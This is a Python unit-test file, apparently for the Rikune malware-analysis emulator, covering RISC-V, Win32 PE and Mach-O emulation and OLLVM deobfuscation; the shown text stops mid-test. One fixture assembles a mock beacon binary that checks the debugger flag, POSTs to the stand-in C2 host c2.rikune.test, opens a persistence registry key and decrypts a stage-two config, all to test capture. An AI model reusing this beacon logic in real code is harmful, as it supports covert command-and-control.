"""Unit tests for Rikune v2.7.0 Lane 1: platform_stubs wiring in unicorn_emu + Clang -O1 OLLVM CFF."""

from __future__ import annotations

import struct
from pathlib import Path

import pytest

from rikune.core.models import BasicBlock, BinaryMetadata, CfgResult, ImportEntry, SectionInfo
from rikune.graph.deobf_cfg import deobfuscate_cfg
from rikune.static.formats import parse_binary_metadata
from rikune.verify.peb import (
    PEB_BASE_32,
    SYNTHETIC_KERNEL32_BASE_32,
    SYNTHETIC_NTDLL_BASE_32,
)
from rikune.verify.platform_stubs import is_riscv_available
from rikune.verify.unicorn_emu import emulate_bytes, emulate_function

# ===========================================================================
# Helpers: RISC-V instruction encoders & minimal ELF32 / ELF64 / PE32 / Mach-O
# ===========================================================================


def _rv_addi(rd: int, rs1: int, imm: int) -> int:
    return ((imm & 0xFFF) << 20) | ((rs1 & 0x1F) << 15) | (0 << 12) | ((rd & 0x1F) << 7) | 0x13


def _rv_add(rd: int, rs1: int, rs2: int) -> int:
    return (0 << 25) | ((rs2 & 0x1F) << 20) | ((rs1 & 0x1F) << 15) | (0 << 12) | ((rd & 0x1F) << 7) | 0x33


def _rv_auipc(rd: int, imm20: int) -> int:
    return ((imm20 & 0xFFFFF) << 12) | ((rd & 0x1F) << 7) | 0x17


def _rv_ret() -> int:
    return (1 << 15) | 0x67  # jalr x0, ra, 0


def _build_minimal_riscv_elf(code: bytes, *, bits: int, vaddr: int = 0x10000) -> bytes:
    """Build a minimal valid ELF64 or ELF32 RISC-V binary with a single PT_LOAD segment."""
    if bits == 64:
        ehdr_size = 64
        phdr_size = 56
        code_off = 0x100
        e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
        ehdr = struct.pack(
            "<16sHHIQQQIHHHHHH",
            e_ident,
            2,  # ET_EXEC
            243,  # EM_RISCV
            1,  # EV_CURRENT
            vaddr,  # e_entry
            ehdr_size,  # e_phoff
            0,  # e_shoff
            0,  # e_flags
            ehdr_size,
            phdr_size,
            1,  # e_phnum
            0,
            0,
            0,
        )
        file_sz = code_off + len(code)
        phdr = struct.pack(
            "<IIQQQQQQ",
            1,  # PT_LOAD
            5,  # PF_R | PF_X
            code_off,  # p_offset
            vaddr,  # p_vaddr
            vaddr,  # p_paddr
            len(code),  # p_filesz
            max(len(code), 0x1000),  # p_memsz
            0x1000,  # p_align
        )
        header = (ehdr + phdr).ljust(code_off, b"\x00")
        assert len(header) + len(code) == file_sz
        return header + code

    ehdr_size = 52
    phdr_size = 32
    code_off = 0x100
    e_ident = b"\x7fELF\x01\x01\x01" + b"\x00" * 9
    ehdr = struct.pack(
        "<16sHHIIIIIHHHHHH",
        e_ident,
        2,  # ET_EXEC
        243,  # EM_RISCV
        1,  # EV_CURRENT
        vaddr,  # e_entry
        ehdr_size,  # e_phoff
        0,  # e_shoff
        0,  # e_flags
        ehdr_size,
        phdr_size,
        1,  # e_phnum
        0,
        0,
        0,
    )
    phdr = struct.pack(
        "<IIIIIIII",
        1,  # PT_LOAD
        code_off,  # p_offset
        vaddr,  # p_vaddr
        vaddr,  # p_paddr
        len(code),  # p_filesz
        max(len(code), 0x1000),  # p_memsz
        5,  # PF_R | PF_X
        0x1000,  # p_align
    )
    header = (ehdr + phdr).ljust(code_off, b"\x00")
    return header + code


def _build_minimal_pe32(
    code: bytes,
    imports_by_dll: list[tuple[str, list[str]]],
    extra_rdata: dict[int, bytes] | None = None,
    image_base: int = 0x0040_0000,
) -> tuple[bytes, dict[str, int]]:
    """Build a minimal valid PE32 (x86 32-bit) executable with multi-DLL IAT in `.rdata`."""
    text_rva = 0x1000
    rdata_rva = 0x2000

    rdata = bytearray(0x800)
    iat_cursor = 0x000
    ilt_cursor = 0x100
    idt_cursor = 0x200
    str_cursor = 0x300

    iat_vas: dict[str, int] = {}
    for dll_name, funcs in imports_by_dll:
        dll_bytes = dll_name.encode("ascii") + b"\x00"
        dll_rva = rdata_rva + str_cursor
        rdata[str_cursor : str_cursor + len(dll_bytes)] = dll_bytes
        str_cursor = (str_cursor + len(dll_bytes) + 3) & ~3

        first_thunk_rva = rdata_rva + iat_cursor
        orig_first_thunk_rva = rdata_rva + ilt_cursor
        for fn in funcs:
            hn_rva = rdata_rva + str_cursor
            hn_entry = struct.pack("<H", 0) + fn.encode("ascii") + b"\x00"
            if len(hn_entry) % 2:
                hn_entry += b"\x00"
            rdata[str_cursor : str_cursor + len(hn_entry)] = hn_entry
            str_cursor += len(hn_entry)

            struct.pack_into("<I", rdata, iat_cursor, hn_rva)
            struct.pack_into("<I", rdata, ilt_cursor, hn_rva)
            iat_vas[fn] = image_base + rdata_rva + iat_cursor
            iat_cursor += 4
            ilt_cursor += 4

        # NUL-terminate IAT / ILT for this DLL
        iat_cursor += 4
        ilt_cursor += 4

        # IMAGE_IMPORT_DESCRIPTOR (20 bytes)
        struct.pack_into(
            "<IIIII",
            rdata,
            idt_cursor,
            orig_first_thunk_rva,
            0,
            0,
            dll_rva,
            first_thunk_rva,
        )
        idt_cursor += 20

    for off, blob in (extra_rdata or {}).items():
        rdata[off : off + len(blob)] = blob

    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)

    pe_sig = b"PE\x00\x00"
    coff = struct.pack("<HHIIIHH", 0x014C, 2, 0, 0, 0, 224, 0x0102)  # IMAGE_FILE_MACHINE_I386

    opt = bytearray(224)
    struct.pack_into("<H", opt, 0, 0x010B)  # PE32
    struct.pack_into("<BB", opt, 2, 14, 0)
    struct.pack_into("<III", opt, 4, 0x400, 0x800, 0)
    struct.pack_into("<III", opt, 16, text_rva, text_rva, rdata_rva)
    struct.pack_into("<I", opt, 28, image_base)
    struct.pack_into("<II", opt, 32, 0x1000, 0x200)
    struct.pack_into("<HHHHHH", opt, 40, 6, 0, 0, 0, 6, 0)
    struct.pack_into("<III", opt, 56, 0x3000, 0x200, 0)
    struct.pack_into("<HH", opt, 68, 3, 0x0100)
    struct.pack_into("<IIII", opt, 72, 0x100000, 0x1000, 0x100000, 0x1000)
    struct.pack_into("<II", opt, 88, 0, 16)
    struct.pack_into("<II", opt, 96 + 1 * 8, rdata_rva + 0x200, (len(imports_by_dll) + 1) * 20)
    struct.pack_into("<II", opt, 96 + 12 * 8, rdata_rva, iat_cursor)

    text_raw_sz = max(0x400, ((len(code) + 0x1FF) // 0x200) * 0x200)
    sec_text = struct.pack(
        "<8sIIIIIIHHI",
        b".text\x00\x00\x00",
        max(len(code), 0x10),
        text_rva,
        text_raw_sz,
        0x200,
        0,
        0,
        0,
        0,
        0x60000020,
    )
    sec_rdata = struct.pack(
        "<8sIIIIIIHHI",
        b".rdata\x00\x00",
        len(rdata),
        rdata_rva,
        len(rdata),
        0x200 + text_raw_sz,
        0,
        0,
        0,
        0,
        0xC0000040,
    )

    hdrs = (bytes(dos) + pe_sig + coff + bytes(opt) + sec_text + sec_rdata).ljust(0x200, b"\x00")
    return hdrs + code.ljust(text_raw_sz, b"\x00") + bytes(rdata), iat_vas


# ===========================================================================
# 1. RISC-V 64 & 32 Native `emulate_function` + `emulate_bytes` Tests
# ===========================================================================


@pytest.mark.skipif(not is_riscv_available(), reason="Unicorn RISC-V backend unavailable")
def test_emulate_function_riscv64_elf_args_and_ecall(tmp_path: Path) -> None:
    """Emulate a real ELF64 RISC-V binary: argument passing (a0..a2), ret via ra, and Linux ecall."""
    base = 0x10000
    # Function 1 @ base+0x00: a0 = a0 + a1 + a2; ret
    fn1 = struct.pack("<III", _rv_add(10, 10, 11), _rv_add(10, 10, 12), _rv_ret())

    # Function 2 @ base+0x40: write(1, msg, len) + getpid() + exit(42)
    msg = b"rv64-elf-ok\n"
    fn2_insns = [
        _rv_addi(10, 0, 1),  # fd = 1
        _rv_auipc(11, 0),  # a1 = pc (fn2 + 4)
        _rv_addi(11, 11, 44),  # a1 = fn2 + 48 -> msg (12 insns * 4 = 48)
        _rv_addi(12, 0, len(msg)),  # count = len(msg)
        _rv_addi(17, 0, 64),  # a7 = SYS_write
        0x00000073,  # ecall
        _rv_addi(17, 0, 172),  # a7 = SYS_getpid
        0x00000073,  # ecall
        _rv_addi(10, 0, 42),  # exit_code = 42
        _rv_addi(17, 0, 93),  # a7 = SYS_exit
        0x00000073,  # ecall
        _rv_ret(),
    ]
    fn2 = struct.pack(f"<{len(fn2_insns)}I", *fn2_insns) + msg
    blob = fn1.ljust(0x40, b"\x00") + fn2

    elf_path = tmp_path / "sample_rv64.elf"
    elf_path.write_bytes(_build_minimal_riscv_elf(blob, bits=64, vaddr=base))
    meta = parse_binary_metadata(elf_path)
    assert meta.file_format == "elf"
    assert meta.arch in ("riscv64", "riscv32")

    res1 = emulate_function(elf_path, meta, start_address=base, args=[10, 20, 12])
    assert res1.ok is True, res1.error
    assert res1.arch == "riscv64"
    assert res1.return_value == 42
    assert res1.registers["a0"] == 42
    assert res1.stop_reason == "completed"

    res2 = emulate_function(elf_path, meta, start_address=base + 0x40)
    assert res2.ok is True, res2.error
    assert res2.arch == "riscv64"
    assert res2.stop_reason == "syscall_exit:42"
    assert res2.return_value == 42
    assert res2.memory_reads["__syscall_stdout__"]["ascii"] == "rv64-elf-ok\n"
    sc_names = [c["name"] for c in res2.memory_reads["__syscalls__"]["calls"]]
    assert sc_names == ["write", "getpid", "exit"]


@pytest.mark.skipif(not is_riscv_available(), reason="Unicorn RISC-V backend unavailable")
def test_emulate_function_riscv32_elf_and_bytes(tmp_path: Path) -> None:
    """Emulate a real ELF32 RISC-V binary and standalone RV32 bytes."""
    base = 0x10000
    code = struct.pack("<II", _rv_addi(10, 10, 17), _rv_ret())
    elf_path = tmp_path / "sample_rv32.elf"
    elf_path.write_bytes(_build_minimal_riscv_elf(code, bits=32, vaddr=base))
    meta = parse_binary_metadata(elf_path)
    assert meta.arch == "riscv32"

    res = emulate_function(elf_path, meta, start_address=base, args=[25])
    assert res.ok is True, res.error
    assert res.return_value == 42
    assert res.registers["a0"] == 42

    res_bytes = emulate_bytes(code, arch="riscv32", args=[100])
    assert res_bytes.ok is True, res_bytes.error
    assert res_bytes.return_value == 117


# ===========================================================================
# 2. Win32 (x86 32-bit PE) PEB/TEB + WinApiStubRecorder Integration Tests
# ===========================================================================


def test_emulate_function_win32_pe_peb_and_winapi_recorder(tmp_path: Path) -> None:
    """Emulate a 32-bit PE32 calling WinINet/Advapi32/Crypt32 IAT stubs + walking Win32 PEB."""
    image_base = 0x0040_0000
    text_va = image_base + 0x1000
    rdata_va = image_base + 0x2000

    # Place ASCII strings and buffers at fixed offsets inside `.rdata`
    agent_off = 0x500
    host_off = 0x520
    verb_off = 0x540
    path_off = 0x560
    subkey_off = 0x580
    hkey_out_off = 0x5C0
    crypt_buf_off = 0x5E0
    crypt_len_off = 0x600

    payload_plain = b"C2_STAGE2_CFG"
    extra_rdata = {
        agent_off: b"RikuneBot/2.7\x00",
        host_off: b"c2.rikune.test\x00",
        verb_off: b"POST\x00",
        path_off: b"/api/beacon\x00",
        subkey_off: b"Software\\RikuneTest\\Persist\x00",
        hkey_out_off: b"\x00" * 4,
        crypt_buf_off: payload_plain,
        crypt_len_off: struct.pack("<I", len(payload_plain)),
    }

    imports_spec = [
        ("wininet.dll", ["InternetOpenA", "InternetConnectA", "HttpOpenRequestA"]),
        ("advapi32.dll", ["RegOpenKeyExA"]),
        ("crypt32.dll", ["CryptDecrypt"]),
    ]

    # First pass to obtain exact IAT VAs
    _, iat_vas = _build_minimal_pe32(b"\xc3", imports_spec, extra_rdata=extra_rdata, image_base=image_base)

    # Assemble Win32 stdcall function at text_va:
    # 1. Verify PEB via fs:[0x30] -> BeingDebugged == 0 (accumulate into ebx)
    # 2. InternetOpenA("RikuneBot/2.7", 0, 0, 0, 0)
    # 3. InternetConnectA(hInet=eax, "c2.rikune.test", 443, 0, 0, 3, 0, 0)
    # 4. HttpOpenRequestA(hConn=eax, "POST", "/api/beacon", 0, 0, 0, 0x00800000, 0)
    # 5. RegOpenKeyExA(HKCU=0x80000001, "Software\\RikuneTest\\Persist", 0, 0x20019, &hkey_out)
    # 6. CryptDecrypt(0x1337, 0, 1, 0, crypt_buf, &crypt_len)
    # 7. Return 0x1337 in eax (proving stdcall stack remained balanced through all 5 calls!)
    asm = bytearray()
    # push ebp; mov ebp, esp
    asm += b"\x55\x89\xe5"
    # mov eax, fs:[0x30]; movzx ecx, byte ptr [eax+2]; mov edx, fs:[0x18]
    asm += b"\x64\xa1\x30\x00\x00\x00"
    asm += b"\x0f\xb6\x48\x02"  # ecx = BeingDebugged (must be 0)
    asm += b"\x64\x8b\x15\x18\x00\x00\x00"  # edx = TEB self (PEB_BASE_32)

    def _push_imm(val: int) -> None:
        asm.extend(b"\x68" + struct.pack("<I", val & 0xFFFF_FFFF))

    def _call_iat(name: str) -> None:
        asm.extend(b"\xff\x15" + struct.pack("<I", iat_vas[name]))

    # InternetOpenA(agent, 0, 0, 0, 0)
    for v in (0, 0, 0, 0, rdata_va + agent_off):
        _push_imm(v)
    _call_iat("InternetOpenA")

    # InternetConnectA(hInet=eax, host, 443, 0, 0, 3, 0, 0)
    for v in (0, 0, 3, 0, 0, 443, rdata_va + host_off):
        _push_imm(v)
    asm += b"\x50"  # push eax
    _call_iat("InternetConnectA")

    # HttpOpenRequestA(hConn=eax, "POST", "/api/beacon", 0, 0, 0, 0x800000, 0)
    for v in (0, 0x0080_0000, 0, 0, 0, rdata_va + path_off, rdata_va + verb_off):
        _push_imm(v)
    asm += b"\x50"  # push eax
    _call_iat("HttpOpenRequestA")

    # RegOpenKeyExA(HKCU, subkey, 0, 0x20019, &hkey_out)
    for v in (rdata_va + hkey_out_off, 0x20019, 0, rdata_va + subkey_off, 0x8000_0001):
        _push_imm(v)
    _call_iat("RegOpenKeyExA")

    # CryptDecrypt(0x1337, 0, 1, 0, crypt_buf, &crypt_len)
    for v in (rdata_va + crypt_len_off, rdata_va + crypt_buf_off, 0, 1, 0, 0x1337):
        _push_imm(v)
    _call_iat("CryptDecrypt")

    # Check esp == ebp (proves stdcall stack cleanup worked across all 5 calls!)
    # If esp == ebp, eax = 0x1337, else eax = 0xDEAD
    asm += b"\x39\xec"  # cmp esp, ebp
    asm += b"\x74\x07"  # je +7
    asm += b"\xb8" + struct.pack("<I", 0xDEAD)  # mov eax, 0xDEAD
    asm += b"\xeb\x05"  # jmp +5
    asm += b"\xb8" + struct.pack("<I", 0x1337)  # mov eax, 0x1337
    asm += b"\x5d\xc3"  # pop ebp; ret

    pe_bytes, _ = _build_minimal_pe32(bytes(asm), imports_spec, extra_rdata=extra_rdata, image_base=image_base)
    pe_path = tmp_path / "win32_beacon.exe"
    pe_path.write_bytes(pe_bytes)
    meta = parse_binary_metadata(pe_path)
    assert meta.file_format == "pe"
    assert meta.arch == "x86"

    # Even with setup_peb=False, PE32 + enable_stubs=True installs Win32 PEB/TEB via build_win32_peb_layout
    res = emulate_function(
        pe_path,
        meta,
        start_address=text_va,
        enable_stubs=True,
        setup_peb=False,
    )
    assert res.ok is True, res.error
    assert res.return_value == 0x1337

    # Verify __stub_calls__ recorded all 5 WinAPI calls as implemented
    stub_calls = res.memory_reads["__stub_calls__"]["calls"]
    assert [c["symbol"] for c in stub_calls] == [
        "InternetOpenA",
        "InternetConnectA",
        "HttpOpenRequestA",
        "RegOpenKeyExA",
        "CryptDecrypt",
    ]
    assert all(c["implemented"] is True for c in stub_calls)

    # Verify __winapi_stubs__ captured C2 URL, host, registry key, and decrypted buffer
    winapi = res.memory_reads["__winapi_stubs__"]
    assert winapi["total_calls"] == 5
    assert "https://c2.rikune.test/api/beacon" in winapi["captured_urls"]
    assert any(h["host"] == "c2.rikune.test" and h["port"] == 443 for h in winapi["captured_hosts"])
    assert "HKEY_CURRENT_USER\\Software\\RikuneTest\\Persist" in winapi["captured_registry_keys"]
    assert len(winapi["captured_crypto"]) == 1
    assert winapi["captured_crypto"][0]["preview"] == "C2_STAGE2_CFG"

    # Also verify PEB LDR walk on the PE32 finds ntdll.dll, kernel32.dll, and wininet.dll
    code_peb = bytes.fromhex(
        "64a130000000"  # mov eax, fs:[0x30]
        "8b400c"  # mov eax, [eax+0x0c] (Ldr)
        "8b480c"  # mov ecx, [eax+0x0c] (entry0: sample.exe)
        "8b09"  # entry1: ntdll.dll
        "8b5118"  # edx = ntdll base
        "8b09"  # entry2: kernel32.dll
        "8b4118"  # eax = kernel32 base
        "c3"
    )
    res_peb = emulate_bytes(code_peb, arch="x86", setup_peb=True)
    assert res_peb.ok is True, res_peb.error
    assert res_peb.registers["edx"] == SYNTHETIC_NTDLL_BASE_32
    assert res_peb.return_value == SYNTHETIC_KERNEL32_BASE_32
    # TEB self-pointer stays aligned with PEB_BASE_32
    res_teb = emulate_bytes(bytes.fromhex("64a118000000c3"), arch="x86", setup_peb=True)
    assert res_teb.return_value == PEB_BASE_32


# ===========================================================================
# 3. macOS ARM64 Mach-O `_objc_msgSend` Auto-Wiring Tests
# ===========================================================================


def _arm64_blr(rn: int) -> int:
    return 0xD63F0000 | ((rn & 0x1F) << 5)


def _arm64_ldr_x_imm(rt: int, rn: int, imm_bytes: int) -> int:
    assert imm_bytes % 8 == 0
    return 0xF9400000 | (((imm_bytes // 8) & 0xFFF) << 10) | ((rn & 0x1F) << 5) | (rt & 0x1F)


def _arm64_mov_x(rd: int, rm: int) -> int:
    return 0xAA0003E0 | ((rm & 0x1F) << 16) | (rd & 0x1F)


def _arm64_ret() -> int:
    return 0xD65F03C0


def test_emulate_function_macho_arm64_objc_msgsend(tmp_path: Path) -> None:
    """Emulate a Mach-O ARM64 binary wired to ObjCMsgSendStub via `_objc_msgSend` import slot."""
    base = 0x1_0000_0000
    text_va = base + 0x1000
    got_va = base + 0x2000
    data_va = base + 0x3000

    # ARM64 function using GOT slot at x19 (`got_va`, patched automatically to `_objc_msgSend`):
    #   x20 = sel("stringWithUTF8String:")
    #   x21 = cstr("rikune_objc!")  (length 12)
    #   x22 = sel("length")
    #   x23 = sel("isEqualToString:")
    #
    # Sequence:
    #   stp x29, x30, [sp, #-16]!   (0xA9BF7BFD)
    #   ldr x16, [x19]              ; load _objc_msgSend from Mach-O GOT slot
    #   mov x1, x20                 ; SEL = "stringWithUTF8String:"
    #   mov x2, x21                 ; arg = "rikune_objc!"
    #   blr x16                     ; x0 = NSString*
    #   mov x24, x0                 ; save NSString*
    #   mov x1, x23                 ; SEL = "isEqualToString:"
    #   mov x2, x24                 ; arg = self
    #   blr x16                     ; x0 = 1
    #   mov x25, x0                 ; save eq result
    #   mov x0, x24                 ; self = NSString*
    #   mov x1, x22                 ; SEL = "length"
    #   blr x16                     ; x0 = 12
    #   ldp x29, x30, [sp], #16     (0xA8C17BFD)
    #   ret
    insns = [
        0xA9BF7BFD,  # stp x29, x30, [sp, #-16]!
        _arm64_ldr_x_imm(16, 19, 0),  # ldr x16, [x19]
        _arm64_mov_x(1, 20),  # mov x1, x20
        _arm64_mov_x(2, 21),  # mov x2, x21
        _arm64_blr(16),  # blr x16 (_objc_msgSend)
        _arm64_mov_x(24, 0),  # mov x24, x0
        _arm64_mov_x(1, 23),  # mov x1, x23
        _arm64_mov_x(2, 24),  # mov x2, x24
        _arm64_blr(16),  # blr x16 (_objc_msgSend)
        _arm64_mov_x(0, 24),  # mov x0, x24
        _arm64_mov_x(1, 22),  # mov x1, x22
        _arm64_blr(16),  # blr x16 (_objc_msgSend)
        0xA8C17BFD,  # ldp x29, x30, [sp], #16
        _arm64_ret(),
    ]
    code_bytes = struct.pack(f"<{len(insns)}I", *insns)

    # Flat raw image backing our Mach-O metadata (mapped at image_base = base)
    raw_img = bytearray(0x4000)
    raw_img[0x1000 : 0x1000 + len(code_bytes)] = code_bytes
    sel_str_off = 0x3000
    cstr_off = 0x3040
    sel_len_off = 0x3080
    sel_eq_off = 0x30C0
    raw_img[sel_str_off : sel_str_off + 22] = b"stringWithUTF8String:\x00"
    raw_img[cstr_off : cstr_off + 13] = b"rikune_objc!\x00"
    raw_img[sel_len_off : sel_len_off + 7] = b"length\x00"
    raw_img[sel_eq_off : sel_eq_off + 17] = b"isEqualToString:\x00"

    macho_path = tmp_path / "objc_sample_arm64.macho"
    macho_path.write_bytes(bytes(raw_img))

    meta = BinaryMetadata(
        file_format="macho",
        arch="arm64",
        bits=64,
        endianness="little",
        image_base=base,
        entry_point=text_va,
        sections=[
            SectionInfo(name="__text", virtual_address=text_va, virtual_size=0x1000, raw_offset=0x1000, raw_size=0x1000, entropy=0.0),
            SectionInfo(name="__got", virtual_address=got_va, virtual_size=0x1000, raw_offset=0x2000, raw_size=0x1000, entropy=0.0),
            SectionInfo(name="__cstring", virtual_address=data_va, virtual_size=0x1000, raw_offset=0x3000, raw_size=0x1000, entropy=0.0),
        ],
        imports=[
            ImportEntry(name="_objc_msgSend", library="libobjc.A.dylib", address=got_va),
        ],
    )

    res = emulate_function(
        macho_path,
        meta,
        start_address=text_va,
        registers={
            "x0": 0xCAFE_0001,  # NSString class pointer
            "x19": got_va,
            "x20": base + sel_str_off,
            "x21": base + cstr_off,
            "x22": base + sel_len_off,
            "x23": base + sel_eq_off,
        },
        enable_stubs=True,
    )
    assert res.ok is True, res.error
    assert res.return_value == 12  # len("rikune_objc!")

    # Verify __stub_calls__ and __objc_calls__ and __stub_stdout__ all recorded the ObjC sends!
    stub_calls = res.memory_reads["__stub_calls__"]["calls"]
    assert len(stub_calls) == 3
    assert [c["symbol"] for c in stub_calls] == ["objc_msgSend", "objc_msgSend", "objc_msgSend"]
    assert [c["selector"] for c in stub_calls] == [
        "stringWithUTF8String:",
        "isEqualToString:",
        "length",
    ]
    assert stub_calls[1]["return_value"] == 1
    assert stub_calls[2]["return_value"] == 12

    objc_calls = res.memory_reads["__objc_calls__"]["calls"]
    assert len(objc_calls) == 3
    assert "stringWithUTF8String:" in res.memory_reads["__stub_stdout__"]["ascii"]
    assert "isEqualToString:" in res.memory_reads["__stub_stdout__"]["ascii"]
    assert "length" in res.memory_reads["__stub_stdout__"]["ascii"]


# ===========================================================================
# 4. Hardened OLLVM CFG Deobfuscator: Real Clang -O1 ARM64 & x86_64 Patterns
# ===========================================================================


def test_clang_o1_arm64_prologue_hoisted_consts_and_shared_latch() -> None:
    """Unflatten real Clang -O1 ARM64 OLLVM switch: prologue-hoisted mov/movk + shared latch str."""
    cfg = CfgResult(
        backend="capstone",
        address=0x100000334,
        name="_ollvm_switch_arm64",
        blocks=[
            # Prologue hoists 32-bit state constants into w20..w24 and sets initial state in w8
            BasicBlock(
                address=0x100000334,
                size=92,
                instructions=[
                    "0x100000334: sub sp, sp, #0x60",
                    "0x100000350: mov x19, x0",
                    "0x100000354: mov w0, #0",
                    "0x100000358: mov w20, #0xccdd",
                    "0x10000035c: movk w20, #0xaabb, lsl #16",
                    "0x100000360: mov w21, #0x3344",
                    "0x100000364: movk w21, #0x1122, lsl #16",
                    "0x100000368: mov w22, #0x6676",
                    "0x10000036c: movk w22, #0x4455, lsl #16",
                    "0x100000370: mov w23, #0x99aa",
                    "0x100000374: movk w23, #0x7788, lsl #16",
                    "0x100000378: mov w24, #0x6677",
                    "0x10000037c: movk w24, #0x4455, lsl #16",
                    "0x100000380: mov w25, #0x55",
                    "0x100000384: mov w8, #0x3344",
                    "0x100000388: movk w8, #0x1122, lsl #16",
                    "0x10000038c: b #0x1000003a0",
                ],
                jump_target=0x1000003A0,
                fail_target=None,
            ),
            # Worker B (state 0x44556677)
            BasicBlock(
                address=0x100000390,
                size=4,
                instructions=["0x100000390: add w0, w0, #1"],
                jump_target=None,
                fail_target=0x100000394,
            ),
            # Shared tail of Worker B & C setting state = 0xaabbccdd and falling through to shared latch
            BasicBlock(
                address=0x100000394,
                size=12,
                instructions=[
                    "0x100000394: bl #0x100000328",
                    "0x100000398: mov w8, #0xccdd",
                    "0x10000039c: movk w8, #0xaabb, lsl #16",
                ],
                jump_target=None,
                fail_target=0x1000003A0,
            ),
            # Shared latch (fallthrough via fail_target into dispatcher!)
            BasicBlock(
                address=0x1000003A0,
                size=4,
                instructions=["0x1000003a0: str w8, [sp, #0xc]"],
                jump_target=None,
                fail_target=0x1000003A4,
            ),
            # Dispatcher BST comparing against prologue-hoisted w20..w24
            BasicBlock(
                address=0x1000003A4,
                size=12,
                instructions=[
                    "0x1000003a4: ldr w1, [sp, #0xc]",
                    "0x1000003a8: cmp w1, w22",
                    "0x1000003ac: b.gt #0x1000003c4",
                ],
                jump_target=0x1000003C4,
                fail_target=0x1000003B0,
            ),
            BasicBlock(
                address=0x1000003B0,
                size=8,
                instructions=[
                    "0x1000003b0: cmp w1, w20",
                    "0x1000003b4: b.eq #0x1000003f0",
                ],
                jump_target=0x1000003F0,
                fail_target=0x1000003B8,
            ),
            BasicBlock(
                address=0x1000003B8,
                size=8,
                instructions=[
                    "0x1000003b8: cmp w1, w21",
                    "0x1000003bc: b.ne #0x1000003a4",
                ],
                jump_target=0x1000003A4,
                fail_target=0x1000003DC,
            ),
            BasicBlock(
                address=0x1000003C4,
                size=8,
                instructions=[
                    "0x1000003c4: ldr w17, [sp, #0xc]",
                    "0x1000003c6: cmp w17, w24",
                    "0x1000003c8: b.eq #0x100000390",
                ],
                jump_target=0x100000390,
                fail_target=0x1000003CC,
            ),
            BasicBlock(
                address=0x1000003CC,
                size=8,
                instructions=[
                    "0x1000003cc: cmp w17, w23",
                    "0x1000003d0: b.ne #0x1000003a4",
                ],
                jump_target=0x1000003A4,
                fail_target=0x1000003D4,
            ),
            # Worker C (state 0x778899aa)
            BasicBlock(
                address=0x1000003D4,
                size=8,
                instructions=[
                    "0x1000003d4: eor w0, w0, w25",
                    "0x1000003d8: b #0x100000394",
                ],
                jump_target=0x100000394,
                fail_target=None,
            ),
            # Worker A (state 0x11223344): csel using prologue-hoisted w24 & w23 -> shared latch!
            BasicBlock(
                address=0x1000003DC,
                size=20,
                instructions=[
                    "0x1000003dc: mov x0, x19",
                    "0x1000003e0: bl #0x100000328",
                    "0x1000003e4: cmp w0, #0",
                    "0x1000003e8: csel w8, w24, w23, gt",
                    "0x1000003ec: b #0x1000003a0",
                ],
                jump_target=0x1000003A0,
                fail_target=None,
            ),
            # Epilogue (state 0xaabbccdd)
            BasicBlock(
                address=0x1000003F0,
                size=8,
                instructions=[
                    "0x1000003f0: add sp, sp, #0x60",
                    "0x1000003f4: ret",
                ],
                jump_target=None,
                fail_target=None,
            ),
        ],
    )

    res = deobfuscate_cfg(cfg)
    assert res.flattening_detected is True
    assert res.dispatcher is not None
    assert res.dispatcher.dispatcher_addr == 0x1000003A4
    assert res.dispatcher.state_var == "[sp+0xc]"
    assert res.dispatcher.state_map == {
        "0x11223344": 0x1000003DC,
        "0x44556677": 0x100000390,
        "0x778899aa": 0x1000003D4,
        "0xaabbccdd": 0x1000003F0,
    }

    bmap = {b.address: b for b in res.deobfuscated_cfg.blocks}
    # Dispatcher blocks + shared latch removed; 6 real logical blocks remain
    assert 0x1000003A0 not in bmap
    assert 0x1000003A4 not in bmap
    assert set(bmap.keys()) == {
        0x100000334,
        0x1000003DC,
        0x100000390,
        0x1000003D4,
        0x100000394,
        0x1000003F0,
    }
    assert bmap[0x100000334].jump_target == 0x1000003DC
    assert bmap[0x1000003DC].jump_target == 0x100000390
    assert bmap[0x1000003DC].fail_target == 0x1000003D4
    assert bmap[0x100000394].jump_target == 0x1000003F0


def test_clang_o1_x86_64_in_degree_2_shared_latch_and_varying_temps() -> None:
    """Unflatten Clang -O1 x86_64 dispatcher with direct in_degree == 2 (entry + shared latch) & varying temp regs."""
    cfg = CfgResult(
        backend="capstone",
        address=0x401000,
        name="clang_o1_x64_cff",
        blocks=[
            # Entry sets initial state directly in [rbp - 0x4] and hoists 0x22334455 into r14d
            BasicBlock(
                address=0x401000,
                size=24,
                instructions=[
                    "0x401000: push rbp",
                    "0x401001: mov rbp, rsp",
                    "0x401004: mov r14d, 0x22334455",
                    "0x40100a: mov dword ptr [rbp - 0x4], 0x11223344",
                    "0x401011: jmp 0x401020",
                ],
                jump_target=0x401020,
            ),
            # Dispatcher has DIRECT in_degree == 2 (preds = {0x401000, 0x4010f0})
            # Chain of 3 compare blocks reloading [rbp - 0x4] into r8d, esi, ecx
            BasicBlock(
                address=0x401020,
                size=12,
                instructions=[
                    "0x401020: mov r8d, dword ptr [rbp - 0x4]",
                    "0x401024: cmp r8d, 0x11223344",
                    "0x40102a: je 0x401100",
                ],
                jump_target=0x401100,
                fail_target=0x401030,
            ),
            BasicBlock(
                address=0x401030,
                size=12,
                instructions=[
                    "0x401030: mov esi, dword ptr [rbp - 0x4]",
                    "0x401034: cmp esi, 0x22334455",
                    "0x40103a: je 0x401200",
                ],
                jump_target=0x401200,
                fail_target=0x401040,
            ),
            BasicBlock(
                address=0x401040,
                size=12,
                instructions=[
                    "0x401040: mov ecx, dword ptr [rbp - 0x4]",
                    "0x401044: cmp ecx, 0x33445566",
                    "0x40104a: je 0x401300",
                ],
                jump_target=0x401300,
                fail_target=0x401400,  # default -> epilogue (so dispatcher direct in_degree is strictly 2!)
            ),
            # Worker 1: cmove using prologue-hoisted r14d, writes latch reg eax -> shared latch 0x4010f0
            BasicBlock(
                address=0x401100,
                size=20,
                instructions=[
                    "0x401100: cmp edi, 7",
                    "0x401103: mov eax, 0x33445566",
                    "0x401108: cmove eax, r14d",
                    "0x40110c: jmp 0x4010f0",
                ],
                jump_target=0x4010F0,
            ),
            # Worker 2: sets return in ebx, writes exit state 0x44556677 to eax -> shared latch
            BasicBlock(
                address=0x401200,
                size=14,
                instructions=[
                    "0x401200: mov ebx, 1",
                    "0x401205: mov eax, 0x44556677",
                    "0x40120a: jmp 0x4010f0",
                ],
                jump_target=0x4010F0,
            ),
            # Worker 3: sets return in ebx, writes exit state 0x44556677 to eax -> shared latch
